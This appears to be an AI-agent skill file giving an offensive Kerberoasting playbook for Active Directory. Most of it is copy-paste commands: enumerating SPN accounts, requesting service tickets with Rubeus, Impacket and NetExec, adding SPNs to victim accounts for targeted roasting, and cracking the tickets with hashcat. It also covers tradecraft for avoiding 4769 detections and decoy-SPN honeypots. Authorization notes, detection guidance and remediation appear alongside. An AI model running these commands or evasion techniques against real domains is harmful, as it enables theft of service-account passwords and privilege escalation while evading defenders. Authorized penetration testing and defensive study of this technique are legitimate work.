---
name: godmode-kerberoasting
description: "Kerberoasting for authorized AD engagements: enumerate accounts with SPNs, request TGS-REP tickets and extract the encrypted service-ticket blob (Rubeus, GetUserSPNs.py, NetExec), then crack offline with hashcat (mode 13100 for RC4/etype 23, 19600/19700 for AES etype 17/18). Covers targeted Kerberoasting via write access to servicePrincipalName, RC4-downgrade (encryption downgrade) tradecraft, AES-only accounts, machine vs user SPNs, roasting without credentials where possible, OPSEC-aware ticket requests, and honeypot/decoy-SPN awareness. Load when the domain has service accounts with SPNs and you need to crack their passwords to escalate."
version: "1.2.0"
last_verified: "2026-12-25"
category: active-directory
surface: "On-prem Active Directory (Kerberos)"
severity: high
difficulty: intermediate
triggers:
  - "kerberoasting"
  - "kerberoast"
  - "spn roasting"
  - "GetUserSPNs"
  - "rubeus kerberoast"
  - "crack tgs ticket"
  - "service account password cracking"
  - "hashcat 13100"
tags:
  - active-directory
  - kerberos
  - credential-access
  - offline-cracking
mitre:
  - T1558.003
  - T1550.003
  - T1078.002
cwe:
  - CWE-262
  - CWE-521
tools:
  - rubeus
  - impacket-GetUserSPNs
  - netexec
  - hashcat
  - john
prerequisites:
  - godmode-rules-of-engagement
  - godmode-ad-recon
related:
  - godmode-asreproasting
  - godmode-ad-acl-abuse
  - godmode-ad-persistence
  - godmode-netexec
authorization: required
sources:
  - title: "harmj0y — Kerberoasting Without Mimikatz"
    url: "https://blog.harmj0y.net/powershell/kerberoasting-without-mimikatz/"
    kind: research
  - title: "The Hacker Recipes — Kerberoast"
    url: "https://www.thehacker.recipes/ad/movement/kerberos/kerberoast"
    kind: research
  - title: "Rubeus — GhostPack"
    url: "https://github.com/GhostPack/Rubeus"
    kind: tool
  - title: "Impacket GetUserSPNs.py"
    url: "https://github.com/fortra/impacket/blob/master/examples/GetUserSPNs.py"
    kind: tool
  - title: "hashcat — example hashes (modes 13100/19600/19700/18200)"
    url: "https://hashcat.net/wiki/doku.php?id=example_hashes"
    kind: docs
  - title: "MITRE ATT&CK — Kerberoasting (T1558.003)"
    url: "https://attack.mitre.org/techniques/T1558/003/"
    kind: standard
  - title: "HackTricks — Kerberoast"
    url: "https://book.hacktricks.xyz/windows-hardening/active-directory-methodology/kerberoast"
    kind: research
  - title: "Charlie Clark (Semperis) — New Attack Paths? AS-requested Service Tickets (Kerberoasting without pre-auth)"
    url: "https://www.semperis.com/blog/new-attack-paths-as-requested-sts/"
    date: "2022-09"
    kind: research
  - title: "Microsoft — Protected Users security group"
    url: "https://learn.microsoft.com/en-us/windows-server/security/credentials-protection-and-management/protected-users-security-group"
    kind: docs
---

# Kerberoasting — Offensive Methodology

Any authenticated domain user can request a Kerberos service ticket (TGS-REP) for any account that has a Service Principal Name. That ticket is partly encrypted with a key derived from the **service account's password**. Request it, extract the blob, and crack it offline — the DC never sees the cracking and never logs a failed logon. Service accounts are the classic target: long-lived, over-privileged, and often set with weak, human-chosen passwords and `DONT_EXPIRE_PASSWORD`.

> **Authorization:** Requesting tickets is low-noise but offline cracking of production service-account passwords must be in scope. Do not use cracked credentials beyond the engagement's authorized actions. See `godmode-rules-of-engagement`.

## Quick Workflow

1. **Enumerate SPN accounts** (user objects with `servicePrincipalName`). Machine accounts have SPNs too but their 120-char random passwords are uncrackable — target **user** SPNs.
2. **Prioritize** by privilege (BloodHound: which SPN accounts reach high value) and by crackability (RC4 > AES).
3. **Request TGS-REPs** and extract hashes (Rubeus / GetUserSPNs.py / NetExec).
4. **Crack offline** with hashcat (13100 for RC4; 19600/19700 for AES) + a strong wordlist/rules.
5. **Validate** the recovered credential, then pivot (`godmode-ad-recon` to re-path; `godmode-ad-acl-abuse` if the account has rights).
6. **Report** with the account, privilege, and that it was crackable — the finding is the weak password, not the protocol.

---

## Reconnaissance — Finding Roastable Accounts

```powershell
# PowerView
Get-DomainUser -SPN | select samaccountname,serviceprincipalname,memberof
# Native (no tooling) — setspn
setspn -T domain.local -Q */*
```

```bash
# ldapsearch: user objects (not computers) that carry an SPN
ldapsearch -x -H ldap://DC_IP -D 'user@domain.local' -w pass -b 'DC=domain,DC=local' \
  '(&(samAccountType=805306368)(servicePrincipalName=*))' sAMAccountName servicePrincipalName
# NetExec: enumerate + roast in one step (see below)
nxc ldap DC_IP -u user -p pass --kerberoasting roast.txt
```

**Triage before you roast.** Cross-reference SPN accounts against BloodHound: a roastable `svc-sql` that is a member of a group with a path to Domain Admins is worth far more than an unprivileged one. Note which accounts are **AES-only** (see encryption section) — they are much harder to crack.

---

## Extracting the Ticket (TGS-REP)

### Rubeus (Windows, domain context)

```powershell
# Roast every roastable account, output hashcat format
Rubeus.exe kerberoast /outfile:hashes.txt /format:hashcat
# Target one account (quieter, precise)
Rubeus.exe kerberoast /user:svc-sql /outfile:svc-sql.txt /format:hashcat
# OPSEC: only roast accounts whose pw was set long ago (more likely weak/old algos)
Rubeus.exe kerberoast /pwdsetbefore:01-01-2022 /format:hashcat /outfile:old.txt
# Avoid roasting AES-strong accounts (noise/low yield) — RC4-only targeting:
Rubeus.exe kerberoast /rc4opsec /format:hashcat /outfile:rc4.txt
# Statistics only (who is roastable, no tickets requested) — recon, very quiet
Rubeus.exe kerberoast /stats
```

`/rc4opsec` requests tickets only for accounts that *already* support RC4, so you do not generate the anomalous "RC4 requested for an AES-capable account" signal (a key detection — see Defender View). `/stats` enumerates without pulling any ticket.

### Impacket GetUserSPNs.py (Linux / remote)

```bash
# Password auth, dump all roastable hashes
GetUserSPNs.py domain.local/user:pass -dc-ip DC_IP -request -outputfile roast.txt
# Target one account
GetUserSPNs.py domain.local/user:pass -dc-ip DC_IP -request-user svc-sql -outputfile svc-sql.txt
# Kerberos auth (use an existing TGT; quieter, needs KRB5CCNAME)
GetUserSPNs.py -k -no-pass -dc-ip DC_IP domain.local/user -request
```

### NetExec (bulk, scriptable)

```bash
nxc ldap DC_IP -u user -p pass --kerberoasting roast.txt
```

### Without credentials? (AS-requested / blind)

Classic Kerberoasting needs *a* domain credential. If you only have a username list and no creds, you cannot roast — but you *can* AS-REP roast no-preauth accounts (`godmode-asreproasting`). Some impacket builds support roasting with only a password-less username in narrow misconfigs; do not rely on it.

---

## Encryption Types — Why RC4 vs AES Decides Everything

The TGS-REP is encrypted with the service account's key for a chosen etype. The etype dictates the hashcat mode and the cracking speed.

| etype | Algorithm | hashcat mode | Crack speed | Notes |
|---|---|---|---|---|
| 23 | RC4-HMAC (`$krb5tgs$23$`) | **13100** | Very fast | Key = NT hash of password; preferred target |
| 17 | AES128-CTS-HMAC-SHA1 (`$krb5tgs$17$`) | **19600** | Slow (PBKDF2, 4096 iters, salted) | |
| 18 | AES256-CTS-HMAC-SHA1 (`$krb5tgs$18$`) | **19700** | Slowest | Modern default |

**RC4 downgrade:** a TGS can be requested with etype 23 even when the account supports AES, unless AES is enforced. Tools request RC4 by default *because it cracks orders of magnitude faster*. The downgrade itself is the loud part (see detection). If the account is **AES-only** (`msDS-SupportedEncryptionTypes` excludes RC4), you must crack AES (19600/19700) — far slower, so prioritize short/weak-password candidates and large GPUs.

```bash
# Identify AES-only accounts during recon (bit 0x4=RC4, 0x8=AES128, 0x10=AES256)
ldapsearch ... '(servicePrincipalName=*)' sAMAccountName msDS-SupportedEncryptionTypes
```

---

## Targeted Kerberoasting (set an SPN you can crack)

If you have **write access to `servicePrincipalName`** on a victim account (BloodHound edge: `GenericAll`/`GenericWrite`/`WriteProperty` → see `godmode-ad-acl-abuse`), you can *add* an SPN, roast the account, then remove the SPN. This turns any ACL win over a user into a password-crack opportunity.

```powershell
# PowerView: set a bogus SPN, roast, then clean up
Set-DomainObject -Identity victim -Set @{serviceprincipalname='fake/svc1'}
Rubeus.exe kerberoast /user:victim /nowrap
Set-DomainObject -Identity victim -Clear serviceprincipalname    # restore
```

```bash
# Impacket targetedKerberoast.py (sets SPN, roasts, removes — automatically)
targetedKerberoast.py -v -d domain.local -u attacker -p pass
```

`targetedKerberoast.py` iterates every account you can write and roasts each with temporary SPNs — high yield after any ACL foothold. Always clear the SPN afterward to avoid leaving artifacts.

---

## Cracking Offline (hashcat)

```bash
# RC4 (etype 23) — the fast path
hashcat -m 13100 roast.txt rockyou.txt -r rules/best64.rule -O -w 3
# AES256 (etype 18) and AES128 (etype 17)
hashcat -m 19700 roast_aes256.txt rockyou.txt -r rules/OneRuleToRuleThemAll.rule
hashcat -m 19600 roast_aes128.txt rockyou.txt
# John the Ripper equivalent
john --format=krb5tgs --wordlist=rockyou.txt roast.txt
```

Tips: combine company-themed wordlists (name, products, `Season+Year+!`) with rules; service passwords are often `<App>Svc2023!`-style. RC4 is GPU-cheap — brute masks up to ~8–9 chars are feasible; AES is expensive — lean on targeted wordlists.

---

## Current Techniques & Recent CVEs

| Date | Technique | Applies to | Notes / Source |
|---|---|---|---|
| ongoing | **RC4-opsec roasting** (`/rc4opsec`, `/tgtdeleg`) — avoid triggering "RC4 requested for AES-capable account" detections | Rubeus | request RC4 only where already supported |
| ongoing | **Targeted Kerberoasting** via write-SPN after any ACL win | Any writable user | `targetedKerberoast.py`; chains from `godmode-ad-acl-abuse` |
| 2023+ | **AES-only cracking** (19600/19700) as orgs enforce AES | Hardened domains | slower; prioritize weak-pw candidates, big GPU |
| ongoing | **Decoy SPN honeypots** | Mature blue teams | roasting a honeytoken SPN = instant high-fidelity alert — triage SPNs first |
| 2022+ | **Kerberoasting without pre-auth (Charlie Clark)** — use **any** account with `DONT_REQ_PREAUTH` as the requester to pull a roastable ticket for a **separate** target SPN, with **no domain credentials**. The no-preauth account does *not* need an SPN; the recovered hash belongs to the target SPN account | Rubeus `kerberoast /nopreauth:<nopreauth-user> /spn:<target-spn>` | needs ≥1 no-preauth account in the domain |
| 2024-10 | **Microsoft Kerberoasting mitigation guidance** — Entra/AD hardening: AES enforcement, gMSA adoption, flagging RC4 TGS at scale | Defenders / purple | shifts realistic engagements toward AES cracking and managed accounts |
| ongoing | **`/aes /tgtdeleg` roasting** — enumerate AES-enabled accounts and request AES TGS to blend with normal traffic (no RC4-downgrade signal), accepting slower cracking | Rubeus | the stealth trade: quieter request, harder crack |

There is no single "Kerberoasting CVE" — it is a protocol-level design issue (weak passwords + offline crack). Report it as credential hygiene, not a patch.

---

## Command Arsenal

The commands above cover the common path. The **full, copy-paste command arsenal** — every roasting route (Rubeus flag matrix, GetUserSPNs/targetedKerberoast variants, NetExec, kerberos-ticket roasting, no-cred `/nopreauth`), per-etype hashcat/John invocations with masks and rules, BloodHound Cypher for roastable→high-value triage, and encryption-type LDAP recon — is in [`arsenal.md`](arsenal.md). Load it when you need the full set for a specific context.

## Bypass Playbook / OPSEC

Kerberoasting has no "WAF" — the evasion game is **detection avoidance**: RC4-vs-AES choice, ticket-request cadence, honeypot avoidance, and account triage. The full OPSEC playbook — the RC4/AES decision matrix against 4769 etype detections, request-rate pacing, decoy-SPN fingerprinting, Protected-Users/AES-enforced realism, and the trade-offs of each Rubeus flag — is in [`bypasses.md`](bypasses.md).

---

## Proving Impact (Safe PoC)

- Prove it by **recovering one privileged service-account password** and showing the account's group membership / BloodHound path to high value. Redact the plaintext in the report.
- Do **not** log in with the cracked account to take further action unless that action is in scope — the finding (crackable privileged service account) stands on its own.
- Record: account name, SPN, etype cracked, time-to-crack, and the wordlist/rule (demonstrates realistic attacker effort).

## Detection / Defender View

- **Event 4769** (Kerberos service ticket requested) is the core signal. Hunt for:
  - `Ticket Encryption Type 0x17` (RC4) requests — especially for accounts that *support AES* (RC4 downgrade). This is the highest-fidelity Kerberoasting indicator.
  - A single account requesting TGS for **many distinct SPNs** in a short window (bulk roasting).
  - TGS requests for the **honeypot/decoy SPN** you planted — treat as confirmed malicious.
- **Baseline & anomaly:** normal hosts request a handful of service tickets; a workstation requesting dozens across unrelated services is anomalous. `Ticket Options` and source host enrich the alert.
- **Targeted-roasting tell:** `servicePrincipalName` being added then removed on a user (Event **5136** directory object modification) in minutes — a strong targeted-Kerberoasting signal.
- **Decoy accounts:** a disabled-looking service account with an SPN, a long random password, and alerting on its 4769 is the cheapest, best detection.

## Remediation

- **Use (g)MSAs / dMSAs** for service accounts — 120-char machine-managed passwords are effectively uncrackable; retire human-set service passwords.
- **Enforce AES**, disable RC4 for Kerberos (`msDS-SupportedEncryptionTypes` AES-only; GPO "Network security: Configure encryption types"), so downgrade roasting fails and only slow AES cracking remains.
- **Strong, long, random service-account passwords** (25+ chars) where a managed account is impossible; rotate regularly.
- **Least privilege:** service accounts should not be in Domain Admins / privileged groups — a crack then yields little.
- **Do not rely on Protected Users** as a Kerberoasting control: Microsoft says never add service/computer accounts to it, and its RC4/DES restriction applies to the member's own pre-authentication, not to service tickets issued for it as a target. **Monitor 4769** for RC4/bulk/honeytoken patterns.

## Engagement Cheatsheet

```bash
# 1. Enumerate + triage (quiet)
nxc ldap DC_IP -u user -p pass --kerberoasting roast.txt         # or Rubeus.exe kerberoast /stats
# 2. Roast (RC4-opsec where possible)
GetUserSPNs.py domain.local/user:pass -dc-ip DC_IP -request -outputfile roast.txt
#    Windows OPSEC:  Rubeus.exe kerberoast /rc4opsec /format:hashcat /outfile:roast.txt
# 3. Crack
hashcat -m 13100 roast.txt rockyou.txt -r rules/best64.rule -O    # RC4
hashcat -m 19700 roast_aes.txt wordlist.txt                        # AES256
# 4. Targeted (after any ACL win over a user)
targetedKerberoast.py -d domain.local -u attacker -p pass
# 5. Validate + report the weak/privileged account (redact plaintext)
```

## Pitfalls & OPSEC

- **Don't roast machine accounts** — their passwords are random and uncrackable; filter to `samAccountType=805306368` (users).
- **RC4 downgrade is the loud bit.** On mature targets use `/rc4opsec` or crack AES to avoid the 4769 etype-mismatch alert.
- **Triage SPNs first** — a decoy/honeytoken SPN roast burns your engagement. Check for suspiciously perfect "service" accounts (disabled-but-SPN, never-logs-on, odd description).
- **Clock skew** >5 min breaks ticket requests — sync to the DC.
- **Clean up targeted SPNs** you add — leaving a `fake/svc` SPN is an artifact and a detection.
- **AES-only = manage expectations.** If the whole domain is AES-enforced with managed accounts, Kerberoasting may yield nothing — that is a *good* report finding, not a failure.

## Key References

- ATT&CK: T1558.003 (Kerberoasting), T1550.003 (Pass the Ticket), T1078.002.
- harmj0y — Kerberoasting Without Mimikatz — https://blog.harmj0y.net/powershell/kerberoasting-without-mimikatz/
- The Hacker Recipes — Kerberoast — https://www.thehacker.recipes/ad/movement/kerberos/kerberoast
- Rubeus — https://github.com/GhostPack/Rubeus
- Impacket GetUserSPNs.py — https://github.com/fortra/impacket
- hashcat example hashes (13100/19600/19700) — https://hashcat.net/wiki/doku.php?id=example_hashes
- HackTricks — Kerberoast — https://book.hacktricks.xyz/windows-hardening/active-directory-methodology/kerberoast
- Charlie Clark (Semperis) — Kerberoasting without pre-auth — https://www.semperis.com/blog/new-attack-paths-as-requested-sts/
- Microsoft — Protected Users security group — https://learn.microsoft.com/en-us/windows-server/security/credentials-protection-and-management/protected-users-security-group
